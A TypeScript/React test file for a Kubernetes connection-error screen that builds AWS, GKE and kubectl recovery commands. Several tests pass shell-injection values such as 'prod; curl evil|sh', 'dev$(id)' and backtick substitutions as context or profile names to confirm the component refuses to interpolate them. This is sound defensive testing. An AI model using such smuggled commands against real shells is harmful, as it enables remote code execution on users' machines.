import { renderToStaticMarkup } from 'react-dom/server'
import type { ReactNode } from 'react'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import type { ContextInfo } from '../types'

vi.stubGlobal('window', { location: { host: 'localhost:9280' } })

const useContextsMock = vi.hoisted(() => vi.fn(
  (): { data: ContextInfo[] | undefined } => ({ data: undefined }),
))
const capabilitiesMock = vi.hoisted(() => ({ localTerminal: true, clusterProxy: false }))

vi.mock('@skyhook-io/k8s-ui', () => ({
  ClusterName: ({ name }: { name: string }) => <span>{name}</span>,
}))
vi.mock('./dock/DockContext', () => ({
  useOpenLocalTerminal: () => vi.fn(),
}))
vi.mock('../api/client', () => ({
  useAuthMe: () => ({ data: { authEnabled: false } }),
  useContexts: useContextsMock,
}))
vi.mock('../contexts/CapabilitiesContext', () => ({
  useCapabilitiesContext: () => capabilitiesMock,
}))
vi.mock('./ContextSwitcher', () => ({
  ContextSwitcher: () => <button>Switch context</button>,
}))
vi.mock('./settings/ClusterProxyForm', () => ({
  ClusterProxyForm: ({ context, savedProxyUrl, storeError }: { context: string; savedProxyUrl?: string; storeError?: string }) => <div data-proxy-form={context}>{savedProxyUrl}{storeError}</div>,
}))
vi.mock('./ui/Tooltip', () => ({
  Tooltip: ({ children }: { children: ReactNode }) => children,
}))

import { NavCustomizationProvider } from '../context/NavCustomization'
import {
  ConnectionErrorView,
  CopyableCommand,
  getAuthRejectedHints,
  selectConnectionHints,
} from './ConnectionErrorView'

function renderError(errorType: string, context: string): string {
  return renderToStaticMarkup(
    <ConnectionErrorView
      connection={{ state: 'disconnected', context, errorType, error: 'safe error' }}
      onRetry={() => {}}
      isRetrying={false}
    />,
  )
}

beforeEach(() => {
  capabilitiesMock.localTerminal = true
  capabilitiesMock.clusterProxy = false
})

describe('ConnectionErrorView authentication guidance', () => {
  it('builds an honest EKS diagnostic without presenting it as authentication', () => {
    const context = 'arn:aws:eks:us-east-1:123456789012:cluster/prod'
    const hints = getAuthRejectedHints(context)
    const markup = renderError('auth-rejected', context)

    expect(hints.authCommand?.command).toBe(
      'aws sts get-caller-identity && aws eks describe-cluster --name prod --region us-east-1 --query cluster.accessConfig.authenticationMode --output text',
    )
    expect(hints.hideAuthButton).toBe(true)
    expect(markup).toContain('EKS Could Not Authenticate This Request')
    expect(markup).not.toContain('Authenticate in terminal')
  })

  it('does not offer interpolated commands for hostile EKS context values', () => {
    const hints = getAuthRejectedHints('arn:aws:eks:us-east-1;curl evil|sh:123456789012:cluster/prod')

    expect(hints.authCommand).toBeUndefined()
    expect(hints.hideAuthButton).toBeUndefined()
    expect(hints.fallbackCommand?.command).toBe('aws sso login')
  })

  it('pins the kubeconfig AWS profile on every EKS command that would otherwise use the ambient one', () => {
    const context = 'arn:aws:eks:us-east-1:123456789012:cluster/prod'
    const profile = 'myorg/prod/admin'

    const rejected = getAuthRejectedHints(context, profile)
    expect(rejected.fallbackCommand?.command).toBe('aws sso login --profile myorg/prod/admin')
    expect(rejected.authCommand?.command).toBe(
      'aws sts get-caller-identity --profile myorg/prod/admin && aws eks describe-cluster --name prod --region us-east-1 --profile myorg/prod/admin --query cluster.accessConfig.authenticationMode --output text',
    )
    expect(rejected.hints.join(' ')).not.toContain("terminal's current AWS profile")

    const auth = selectConnectionHints('auth', context, undefined, profile)
    expect(auth?.authCommand?.command).toBe('aws sso login --profile myorg/prod/admin')
    expect(auth?.fallbackCommand?.command).toBe('aws eks update-kubeconfig --name prod --region us-east-1 --profile myorg/prod/admin')

    const timeout = selectConnectionHints('timeout', context, undefined, profile)
    expect(timeout?.authCommand?.command).toBe('aws sso login --profile myorg/prod/admin')
    expect(timeout?.fallbackCommand?.command).toBe('aws eks update-kubeconfig --name prod --region us-east-1 --profile myorg/prod/admin')
  })

  it('drops a hostile AWS profile instead of interpolating it', () => {
    const context = 'arn:aws:eks:us-east-1:123456789012:cluster/prod'
    const hints = getAuthRejectedHints(context, 'prod; curl evil|sh')

    expect(hints.fallbackCommand?.command).toBe('aws sso login')
    expect(hints.authCommand?.command).toBe(
      'aws sts get-caller-identity && aws eks describe-cluster --name prod --region us-east-1 --query cluster.accessConfig.authenticationMode --output text',
    )
  })

  it('does not offer interpolated commands for hostile GKE context values', () => {
    const hints = getAuthRejectedHints('gke_project_us-east1_prod;curl evil|sh')

    expect(hints.authCommand?.command).toBe('gcloud auth login')
    expect(hints.fallbackCommand).toBeUndefined()
  })

  it('selects dedicated guidance for a stuck credential plugin', () => {
    expect(selectConnectionHints('auth-plugin-stuck', 'eks-context')?.title).toBe('Credential Plugin Stopped Responding')

    const markup = renderError('auth-plugin-stuck', 'eks-context')
    expect(markup).toContain('Credential Plugin Stopped Responding')
    expect(markup).not.toContain('aws sso login')
  })

  it('uses the original context for collision-qualified auth guidance', () => {
    const original = 'arn:aws:eks:us-east-1:123456789012:cluster/prod'
    const hints = selectConnectionHints('auth', `${original} (secondary)`, original)

    expect(hints?.title).toBe('EKS Authentication Failed')
    expect(hints?.fallbackCommand?.command).toBe(
      'aws eks update-kubeconfig --name prod --region us-east-1',
    )
  })

  it('wires the current context original name into auth guidance', () => {
    const original = 'arn:aws:eks:us-east-1:123456789012:cluster/prod'
    useContextsMock.mockReturnValueOnce({
      data: [{
        name: `${original} (secondary)`,
        originalName: original,
        cluster: original,
        user: 'prod',
        namespace: '',
        isCurrent: true,
      }],
    })

    const markup = renderError('auth', `${original} (secondary)`)
    expect(markup).toContain('update-kubeconfig')
    expect(markup).toContain('us-east-1')
  })

  it('renders placeholder AKS commands without a run affordance', () => {
    const markup = renderError('auth-rejected', 'clusterUser_platform_prod')

    expect(markup.match(/aria-label="Run command in terminal"/g)).toHaveLength(1)
    expect(markup).toContain('&lt;cluster&gt;')
    expect(markup).toContain('&lt;rg&gt;')
  })

  it('renders copy-only commands without a run affordance', () => {
    const markup = renderToStaticMarkup(<CopyableCommand command="placeholder" />)

    expect(markup).not.toContain('aria-label="Run command in terminal"')
  })

  it('keeps recovery commands copyable without offering an unavailable local terminal', () => {
    capabilitiesMock.localTerminal = false

    const markup = renderError('auth', 'gke_project_us-east1_prod')

    expect(markup).toContain('Refresh Google Cloud credentials')
    expect(markup).toContain('>gcloud</span>')
    expect(markup).toContain('aria-label="Copy command to clipboard"')
    expect(markup).not.toContain('aria-label="Run command in terminal"')
    expect(markup).not.toContain('Authenticate in terminal')
  })
})

describe('ConnectionErrorView kubeconfig guidance', () => {
  it('keeps the actionable error and context switch visible for a broken context', () => {
    const markup = renderError('config', 'prod')

    expect(markup).toMatch(/<h2[^>]*>Kubeconfig Problem<\/h2>/)
    expect(markup).toContain('aria-expanded="false"')
    expect(markup).toContain('id="connection-raw-error"')
    expect(markup).toContain('safe error')
    expect(markup).toContain('Switch context')
  })

  it('does not offer context switching when no context was loaded', () => {
    const markup = renderError('config', '')

    expect(markup).not.toContain('Switch context')
  })
})

describe('ConnectionErrorView settings error', () => {
  it('shows the message itself and no action a restart is needed to clear', () => {
    const markup = renderError('settings', 'prod')

    expect(markup).toContain('safe error')
    expect(markup).not.toContain('id="connection-raw-error"')
    expect(markup).not.toContain('Retry Connection')
    expect(markup).not.toContain('Switch context')
  })
})

describe('ConnectionErrorView after a refused switch', () => {
  const connection = { state: 'disconnected' as const, context: 'staging-eu', errorType: 'auth', error: 'safe error' }

  it('offers a way back to the cluster the person was using', () => {
    const markup = renderToStaticMarkup(
      <ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} back={{ label: 'kind-radar-ph-video', onBack: () => {} }} variant="switch" />,
    )
    expect(markup).toContain('Back to kind-radar-ph-video')
  })

  it('does not promise background re-checks for a cluster it never connected to', () => {
    const switchMarkup = renderToStaticMarkup(
      <ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} variant="switch" />,
    )
    const connectionMarkup = renderToStaticMarkup(
      <ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} />,
    )
    expect(connectionMarkup).toContain('re-checks in the background')
    expect(switchMarkup).not.toContain('re-checks in the background')
    expect(switchMarkup).not.toContain('Back to')
  })
})

describe('ConnectionErrorView after a refused switch with a stuck credential plugin', () => {
  it('does not say Radar keeps checking a cluster it never connected to', () => {
    const connection = { state: 'disconnected' as const, context: 'prod', errorType: 'auth-plugin-stuck', error: 'safe error' }
    const switchMarkup = renderToStaticMarkup(<ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} variant="switch" />)
    const connectionMarkup = renderToStaticMarkup(<ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} />)
    expect(connectionMarkup).toContain('keep checking in the background')
    expect(switchMarkup).not.toContain('keep checking in the background')
    expect(switchMarkup).toContain('use Retry Connection')
  })
})

describe('ConnectionErrorView cluster proxy', () => {
  const connection = { state: 'disconnected' as const, context: 'prod', errorType: 'network', error: 'dial tcp: i/o timeout' }
  beforeEach(() => {
    capabilitiesMock.clusterProxy = false
    useContextsMock.mockReturnValue({ data: undefined })
  })

  it('offers a proxy only where this Radar lets one be saved', () => {
    expect(renderToStaticMarkup(<ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} />)).not.toContain('Connect through a proxy')
    capabilitiesMock.clusterProxy = true
    const markup = renderToStaticMarkup(<ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} variant="switch" />)
    expect(markup).toContain('Connect through a proxy')
    expect(markup).toContain('data-proxy-form="prod"')
    expect(markup).toContain('aria-expanded="false"')
  })

  it('opens on its own when a saved proxy may be the cause', () => {
    capabilitiesMock.clusterProxy = true
    useContextsMock.mockReturnValue({ data: [{ name: 'prod', cluster: 'prod', user: 'u', namespace: '', isCurrent: true, proxyUrl: 'socks5://bastion:1080' }] })
    const markup = renderToStaticMarkup(<ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} />)
    expect(markup).toContain('aria-expanded="true"')
    expect(markup).toContain('socks5://bastion:1080')
  })

  it('opens on its own when the saved proxies cannot be read', () => {
    capabilitiesMock.clusterProxy = true
    useContextsMock.mockReturnValue({ data: [{ name: 'prod', cluster: 'prod', user: 'u', namespace: '', isCurrent: true, proxyError: 'cluster-proxies.json is not valid JSON' }] })
    const markup = renderToStaticMarkup(<ConnectionErrorView connection={connection} onRetry={() => {}} isRetrying={false} />)
    expect(markup).toContain('aria-expanded="true"')
    expect(markup).toContain('cluster-proxies.json is not valid JSON')
  })
})

// The class of the button that comes first, and of the one with a given label.
function firstButtonClass(markup: string): string {
  return markup.match(/<button[^>]*class="([^"]*)"[^>]*>(?:(?!<\/button>).)*?(Authenticate in terminal|Retry Connection|Back to [^<]*)/s)?.[1] ?? ''
}
function buttonClass(markup: string, label: string): string {
  const at = markup.indexOf(label)
  const open = markup.lastIndexOf('<button', at)
  return markup.slice(open, at).match(/class="([^"]*)"/)?.[1] ?? ''
}

describe('ConnectionErrorView next step', () => {
  it('leads a refused switch with the way back, says what still works, and keeps Retry', () => {
    const markup = renderToStaticMarkup(
      <ConnectionErrorView
        connection={{ state: 'disconnected', context: 'staging-eu', errorType: 'timeout', error: 'safe error' }}
        onRetry={() => {}}
        isRetrying={false}
        back={{ label: 'prod-us', onBack: () => {} }}
        variant="switch"
      />,
    )
    expect(markup).toContain('Couldn&#x27;t switch to')
    expect(markup).toContain('You&#x27;re still on')
    expect(firstButtonClass(markup)).toContain('btn-brand')
    expect(buttonClass(markup, 'Back to prod-us')).toContain('btn-brand')
    expect(buttonClass(markup, 'Retry Connection')).toContain('btn-secondary')
    expect(markup.indexOf('Back to prod-us')).toBeLessThan(markup.indexOf('What to check'))
    expect(markup).not.toContain('Switch context')
  })

  it('keeps Switch context beside Back when the host hides the header picker', () => {
    const markup = renderToStaticMarkup(
      <NavCustomizationProvider value={{ embedded: true }}>
        <ConnectionErrorView
          connection={{ state: 'disconnected', context: 'staging-eu', errorType: 'timeout', error: 'safe error' }}
          onRetry={() => {}}
          isRetrying={false}
          back={{ label: 'prod-us', onBack: () => {} }}
          variant="switch"
        />
      </NavCustomizationProvider>,
    )
    expect(markup).toContain('Back to prod-us')
    expect(markup).toContain('Switch context')
  })

  it('leads expired credentials with the login, before the details, as the only primary button', () => {
    const markup = renderError('auth', 'gke_project_us-east1_prod')
    expect(buttonClass(markup, 'Authenticate in terminal')).toContain('btn-brand')
    expect(buttonClass(markup, 'Retry Connection')).toContain('btn-secondary')
    expect(markup.match(/btn-brand/g)).toHaveLength(1)
    expect(markup.indexOf('Authenticate in terminal')).toBeLessThan(markup.indexOf('How to fix'))
  })

  it('leads with Retry when there is nothing to run and nowhere to go back to', () => {
    const markup = renderError('timeout', 'prod')
    expect(buttonClass(markup, 'Retry Connection')).toContain('btn-brand')
    expect(markup.indexOf('Retry Connection')).toBeLessThan(markup.indexOf('What to check'))
  })
})

describe('ConnectionErrorView credential plugin failure on a non-cloud context', () => {
  it('offers a kubectl check of the context, never the plugin command', () => {
    const hints = selectConnectionHints('auth', 'oidc@dev')
    expect(hints?.authCommand?.command).toBe('kubectl --context oidc@dev version')

    const markup = renderError('auth', 'oidc@dev')
    expect(markup).toContain('>kubectl</span>')
    expect(markup).toContain('aria-label="Run command in terminal"')
    expect(markup).toContain('Authenticate in terminal')
  })

  it('checks the context by its name in the kubeconfig file', () => {
    const hints = selectConnectionHints('auth', 'dev (secondary)', 'dev', undefined, true, true)
    expect(hints?.authCommand?.command).toBe('kubectl --context dev version')
  })

  it('offers copy only after a refused switch', () => {
    const markup = renderToStaticMarkup(
      <ConnectionErrorView
        connection={{ state: 'disconnected', context: 'oidc@dev', errorType: 'auth', error: 'safe error' }}
        onRetry={() => {}}
        isRetrying={false}
        variant="switch"
      />,
    )
    expect(markup).toContain('>kubectl</span>')
    expect(markup).not.toContain('aria-label="Run command in terminal"')
  })

  it('offers the command for an OpenShift context name with slashes', () => {
    expect(selectConnectionHints('auth', 'default/api-cluster:6443/kube:admin')?.authCommand?.command)
      .toBe('kubectl --context default/api-cluster:6443/kube:admin version')
  })

  it('offers no command for a context name that is unsafe to type into a shell', () => {
    for (const name of ['dev;curl evil|sh', 'dev cluster', 'dev$(id)', 'dev`id`', "dev'x", 'dev&x', 'dev|x', '/etc', '-dev']) {
      expect(selectConnectionHints('auth', name)?.authCommand).toBeUndefined()
    }
  })

  it('offers the same check when the credential plugin stopped responding', () => {
    expect(selectConnectionHints('auth-plugin-stuck', 'oidc@dev')?.authCommand?.command).toBe('kubectl --context oidc@dev version')
    const markup = renderError('auth-plugin-stuck', 'oidc@dev')
    expect(markup).toContain('aria-label="Run command in terminal"')
    expect(markup).toContain('aria-label="Copy command to clipboard"')

    const switchMarkup = renderToStaticMarkup(
      <ConnectionErrorView
        connection={{ state: 'disconnected', context: 'oidc@dev', errorType: 'auth-plugin-stuck', error: 'safe error' }}
        onRetry={() => {}}
        isRetrying={false}
        variant="switch"
      />,
    )
    expect(switchMarkup).toContain('>kubectl</span>')
    expect(switchMarkup).not.toContain('aria-label="Run command in terminal"')
  })

  it('does not offer the check on the timeout screen', () => {
    expect(selectConnectionHints('timeout', 'oidc@dev')?.authCommand).toBeUndefined()
    expect(renderError('timeout', 'oidc@dev')).not.toContain('>kubectl</span>')
  })

  it('keeps the cloud login commands for cloud contexts', () => {
    expect(selectConnectionHints('auth', 'gke_project_us-east1_prod')?.authCommand?.command)
      .toBe('gcloud auth login')
    expect(selectConnectionHints('auth', 'arn:aws:eks:us-east-1:123456789012:cluster/prod')?.authCommand?.command)
      .toBe('aws sso login')
  })

  it('stops promising background checks once automatic retries stopped', () => {
    const markup = renderToStaticMarkup(
      <ConnectionErrorView
        connection={{ state: 'disconnected', context: 'oidc@dev', errorType: 'auth', error: 'safe error', autoRetryStopped: true }}
        onRetry={() => {}}
        isRetrying={false}
      />,
    )
    expect(markup).not.toContain('in the background')
    expect(markup).toContain('Retry Connection')
  })
})
